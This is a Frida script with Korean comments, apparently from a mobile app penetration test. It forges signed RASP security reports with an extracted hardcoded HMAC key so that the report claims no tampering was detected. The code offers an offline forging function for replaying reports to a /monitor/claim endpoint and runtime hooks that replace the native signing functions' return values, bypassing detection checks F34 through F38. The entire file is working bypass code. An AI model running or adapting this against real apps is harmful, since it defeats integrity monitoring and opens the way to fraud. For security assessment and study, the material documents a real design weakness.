/*
 * report-forge.js — scn00 서명 리포트 위조 (Frida 16.2.1)
 * ---------------------------------------------------------------------------
 * 치명 결함: RASP 리포트의 신뢰근거가 클라이언트 하드코딩 HMAC 대칭키 1개뿐.
 *   키를 추출했으므로, flag '0'(clean) 페이로드를 직접 서명해 **"탐지 흔적 없음"
 *   리포트를 임의 위조** → POST /scenario00/monitor/claim 통과 → F34~F38 전면 우회.
 *   근거: notes/java_analysis.md §6 (payload = "code|nonce|0|", 반환 = base64(payload).hex(hmac)).
 *
 * 2가지 사용법:
 *   (A) 오프라인 위조 [권장·기기 불필요에 가까움]
 *       nonce 만 있으면 forged 문자열 생성 → Burp/curl 로 claim 재전송.
 *       콘솔에서:  rpc.exports.forge('F35', '<서버발급nonce>')
 *   (B) 런타임 치환 [ENABLE_REPLACE=true]
 *       nativeSignedReport(code,nonce) 반환을 live 로 위조 리포트로 교체.
 *       (기본 off — 먼저 (A)로 포맷/서명 검증 후 켜라.)
 *
 * 매핑: STO-HARDCODE-01 = CRY-HARDKEY-01 (확정), 승급 시 RES-* 전면.
 * 실행: frida -U -f kr.co.eqst.pay.s00.localapi -l targets/scn00/frida/report-forge.js
 *       (로드 후 콘솔에서 rpc.exports.forge(...) 호출)
 * ---------------------------------------------------------------------------
 */

'use strict';

var TARGET_SO  = 'libscn00monitor.so';
var JNI_PREFIX = 'Java_kr_co_eqst_pay_s00_Scn00MonitorModule_';
// ★ .rodata 에서 복원된 하드코딩 HMAC 키 (java_analysis.md §6, native 노트 §5).
var HMAC_KEY   = 'SCN00-monitor-hmac-key-v1-eqstlb';
var ENABLE_REPLACE = false;   // (B) 런타임 반환 치환 on/off
var VERBOSE = true;

// 위조 payload 조립: clean = flag '0', evidence 빈 문자열. F37 피닝은 cert_fp 필요(아래 주석).
function cleanPayload(code, nonce) {
  // nativeSignedReport(F34/F35/F36/F38): "code|nonce|0|"
  // nativeSignedReportPinning(F37):     "F37|nonce|<정품 cert_fp_hex>|"  ← MITM 없을 때의 실제 지문 필요
  return [code, nonce, '0', ''].join('|');
}

function log(m) { if (VERBOSE) console.log('[forge] ' + m); }

// ── HMAC-SHA256 + base64: Java bridge (javax.crypto.Mac, android.util.Base64) ──
function hmacSha256Hex(message, key) {
  var S = Java.use('java.lang.String');
  var Mac = Java.use('javax.crypto.Mac');
  var SecretKeySpec = Java.use('javax.crypto.spec.SecretKeySpec');
  var spec = SecretKeySpec.$new(S.$new(key).getBytes('UTF-8'), 'HmacSHA256');
  var mac = Mac.getInstance('HmacSHA256');
  mac.init(spec);
  var out = mac.doFinal(S.$new(message).getBytes('UTF-8'));
  var hex = '';
  for (var i = 0; i < out.length; i++) {
    var b = (out[i] & 0xff).toString(16);
    hex += (b.length === 1 ? '0' : '') + b;
  }
  return hex;
}
function base64Utf8(message) {
  var S = Java.use('java.lang.String');
  var Base64 = Java.use('android.util.Base64');
  return Base64.encodeToString(S.$new(message).getBytes('UTF-8'), 2 /* NO_WRAP */);
}
function signReport(code, nonce) {
  var payload = cleanPayload(code, nonce);
  var signed = base64Utf8(payload) + '.' + hmacSha256Hex(payload, HMAC_KEY);
  log('payload = ' + payload);
  log('forged  = ' + signed);
  return signed;
}

// JNI jstring → JS string (arg 캡처용)
function jstr(env, ptr) {
  if (ptr.isNull()) return null;
  var c = env.getStringUtfChars(ptr, Memory.alloc(1));
  var s = c.readCString();
  env.releaseStringUtfChars(ptr, c);
  return s;
}

// 두 네이티브 서명 함수는 JNI 인자 레이아웃이 다르다(java_analysis.md §3):
//   nativeSignedReport(JNIEnv*, thiz, jstring code,      jstring nonce)                    → a[2]=code,  a[3]=nonce
//   nativeSignedReportPinning(JNIEnv*, thiz, jstring challenge, jstring proxyHost, jint proxyPort) → a[2]=nonce, a[3]=proxyHost
// 피닝은 code 인자가 없다(암묵적 F37). 따라서 함수별로 분기해 nonce를 정확히 캡처한다.
function hookSign() {
  [
    { name: 'nativeSignedReport',        code: null,  nonceArg: 3 },  // code=a[2], nonce=a[3]
    { name: 'nativeSignedReportPinning', code: 'F37', nonceArg: 2 }   // 암묵적 F37, nonce=challenge=a[2]
  ].forEach(function (fn) {
    var shortName = fn.name;
    var p = Module.findExportByName(TARGET_SO, JNI_PREFIX + shortName);
    if (p === null) { log('✗ sign export 미발견: ' + shortName); return; }
    Interceptor.attach(p, {
      onEnter: function (a) {
        try {
          var env = Java.vm.getEnv();
          this.code  = fn.code !== null ? fn.code : jstr(env, a[2]);
          this.nonce = jstr(env, a[fn.nonceArg]);
          log('→ ' + shortName + '(code=' + this.code + ', nonce=' + this.nonce + ')');
        } catch (e) { log('onEnter 읽기 오류: ' + e); }
      },
      onLeave: function (retval) {
        if (!ENABLE_REPLACE) {
          try { log('← 원본 반환 = ' + Java.vm.getEnv().getStringUtfChars(retval, Memory.alloc(1)).readCString()); }
          catch (e) {}
          return;
        }
        // F37 피닝 리포트는 clean '0' 포맷이 아니라 "F37|nonce|<정품 cert_fp_hex>|" 라서
        // cleanPayload()로 위조할 수 없다(cert_fp 미상). 치환 대상에서 제외하고 관측만.
        if (shortName === 'nativeSignedReportPinning') {
          try { log('← [피닝 치환 스킵] 원본 = ' + Java.vm.getEnv().getStringUtfChars(retval, Memory.alloc(1)).readCString()); }
          catch (e) {}
          return;
        }
        try {
          var code = this.code || 'F35';
          var forged = signReport(code, this.nonce);
          var env = Java.vm.tryGetEnv();
          retval.replace(env !== null ? env.newStringUtf(forged) : Memory.allocUtf8String(forged));
          log('← [치환] ' + shortName + ' 반환을 위조 리포트로 교체');
        } catch (e) { log('치환 오류: ' + e); }
      }
    });
    log('✓ hooked ' + shortName + ' @ ' + p + (ENABLE_REPLACE ? ' [치환 ON]' : ' [관측]'));
  });
}

(function main() {
  if (!Java.available) { log('Java VM 불가 — 서명에 Java Mac 필요'); return; }
  Java.perform(function () {
    // 네이티브 서명 함수가 있으면 관측/치환 설치(.so 로드 후). 없으면 rpc 만으로도 성립.
    if (Module.findBaseAddress(TARGET_SO) !== null) { hookSign(); }
    else {
      var armed = false;
      ['android_dlopen_ext', 'dlopen'].forEach(function (sym) {
        var pe = Module.findExportByName(null, sym);
        if (pe === null) return;
        Interceptor.attach(pe, {
          onEnter: function (a) { try { var s = a[0].readUtf8String(); this.hit = (s && s.indexOf(TARGET_SO) !== -1); } catch (e) { this.hit = false; } },
          onLeave: function () { if (this.hit && !armed && Module.findBaseAddress(TARGET_SO) !== null) { armed = true; Java.perform(hookSign); } }
        });
      });
    }
  });

  // (A) 오프라인 위조: 서버 nonce 받아 forged 문자열 생성. 콘솔에서 호출.
  rpc.exports = {
    forge: function (code, nonce) {
      var out = null;
      Java.perform(function () { out = signReport(code || 'F35', nonce); });
      return out;   // base64(payload).hex(hmac) — 그대로 /monitor/claim 바디에 사용
    }
  };
  log('준비 완료. 오프라인 위조:  rpc.exports.forge("F35","<nonce>")  → 반환 문자열을 claim 으로 전송');
})();
